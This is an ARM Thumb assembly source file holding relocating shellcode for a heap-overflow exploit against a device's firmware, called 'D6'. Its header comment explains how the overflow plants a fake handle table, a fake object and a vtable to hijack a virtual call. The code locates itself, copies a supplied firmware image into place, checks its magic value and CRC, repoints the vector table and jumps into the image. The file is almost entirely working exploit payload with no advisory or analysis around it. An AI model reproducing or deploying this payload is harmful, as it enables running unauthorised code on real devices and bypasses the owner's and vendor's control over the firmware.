/*
 * Relocating RAM-only handoff shellcode (D6 "any shift" variant).
 *
 * The stock D6 allocates its 0x1400 decompressor buffer from the main heap.
 * `stage_ram.S` assumes that buffer is exactly BUF (0x20014f70); this variant
 * works for any buffer at or above BUF, up to the point where the read leaves
 * SRAM.  The overflow places:
 *
 *   - a fake handle *table* at payload offset RES_OFF - d for every shift d;
 *   - a fake object at a constant payload offset OBJ_OFF, so its runtime
 *     address is BUF + OBJ_OFF + d;
 *   - a fixed vtable at BUF + VT_OFF whose +0xc word is written per shift,
 *     so it points at this shellcode at BUF + SHELL_OFF + d;
 *   - this shellcode at a constant payload offset SHELL_OFF.
 *
 * The object's runtime address depends on d, but its bytes do not, because
 * it is always read from the same payload offset.  Its +4 field is the fixed
 * absolute vtable address.  The vtable's +0xc word is the only data that has
 * to be per-shift, and it is stored at VT_OFF + 0xc - d.
 *
 * This shellcode therefore has to locate itself: d = pc - SHELL_BASE.  It
 * then copies the image from IMG_ADDR + d (constant payload offset, shifted
 * runtime address) down to the fixed IMG_ADDR, so the image's absolute
 * vectors and stack pointer are correct no matter where the read landed.
 * The copy is forward and dst < src (d >= 0), which is overlap-safe.
 *
 * Failed checks fall through to SYSRESETREQ, exactly like stage_ram.S.
 */
    .syntax unified
    .thumb
    .section .text

    .macro CALL target
    movw    r12, #(((\target) | 1) & 0xffff)
    movt    r12, #(((\target) >> 16) & 0xffff)
    blx     r12
    .endm

    .global _start
_start:
    cpsid   i                   @ no stock ISR may run after VTOR changes

    @ Optional entry probe.  A live run cannot tell "the hijack never
    @ happened" from "the shellcode ran and a check failed": both reach
    @ `reset` (SYSRESETREQ, no delay).  SHELL_DELAY spins here, before any
    @ validation, so a reset that shifts by the delay proves that control
    @ reached this shellcode at all.
    .ifdef SHELL_DELAY
    .if SHELL_DELAY > 0
    movw    r3, #(SHELL_DELAY & 0xffff)
    movt    r3, #((SHELL_DELAY >> 16) & 0xffff)
9:  subs    r3, r3, #1
    bne     9b
    .endif
    .endif

    @ d = runtime address of _start - link-time SHELL_BASE
    adr     r6, _start
    movw    r7, #(SHELL_BASE & 0xffff)
    movt    r7, #((SHELL_BASE >> 16) & 0xffff)
    subs    r7, r6, r7          @ r7 = d
    blt     reset               @ below the model: not supported, fail safe

    @ The image was read to IMG_ADDR + d; copy it to the fixed IMG_ADDR.
    movw    r8, #(IMG_ADDR & 0xffff)
    movt    r8, #((IMG_ADDR >> 16) & 0xffff)
    add     r8, r8, r7          @ src = IMG_ADDR + d

    ldr     r5, [r8, #0x0c]     @ length from the shifted image header
    cmp     r5, #0x100
    blo     reset
    cmp     r5, #0x8000
    bhi     reset

    mov     r9, r8              @ src
    movw    r4, #(IMG_ADDR & 0xffff)
    movt    r4, #((IMG_ADDR >> 16) & 0xffff)
    mov     r10, r4             @ dst
copy:
    ldrb    r0, [r9], #1
    strb    r0, [r10], #1
    subs    r5, #1
    bne     copy

    @ From here on the image is at its link-time address, so the checks in
    @ stage_ram.S apply unchanged.
    ldr     r0, [r4, #8]        @ magic
    movw    r1, #0x494d
    movt    r1, #0x3642
    cmp     r0, r1
    bne     reset

    ldr     r5, [r4, #0x0c]     @ length
    add     r0, r4, #0x20
    subs    r1, r5, #0x20
    CALL    0xdcd08             @ CRC16/CCITT-FALSE
    ldrh    r1, [r4, #0x10]
    cmp     r0, r1
    bne     reset

    @ Reload the header pointer and length after the external call.
    movw    r4, #(IMG_ADDR & 0xffff)
    movt    r4, #((IMG_ADDR >> 16) & 0xffff)
    ldr     r5, [r4, #0x0c]

    movw    r0, #0xed08
    movt    r0, #0xe000
    add     r1, r4, #0x80
    str     r1, [r0]            @ VTOR = image+0x80

    ldr     r0, [r4, #0x80]     @ initial SP from the vector table
    movw    r2, #0x0000
    movt    r2, #0x2000
    cmp     r0, r2
    blo     reset

    movw    r2, #0xae00
    movt    r2, #0x2007
    cmp     r0, r2
    blo     reset

    movw    r2, #0x0000
    movt    r2, #0x2008
    cmp     r0, r2
    bhs     reset
    tst     r0, #7
    bne     reset

    ldr     r1, [r4, #0x84]     @ reset vector from the vector table
    tst     r1, #1
    beq     reset
    bic     r2, r1, #1
    cmp     r2, r4
    blo     reset
    add     r3, r4, r5
    cmp     r2, r3
    bhs     reset

    ldr     r2, [r4, #4]
    cmp     r1, r2
    bne     reset

    dsb
    isb

    mov     sp, r0
    bx      r1

reset:
    movw    r0, #0xed0c
    movt    r0, #0xe000
    movw    r1, #0x0004
    movt    r1, #0x05fa
    str     r1, [r0]            @ SYSRESETREQ
1:
    b       1b
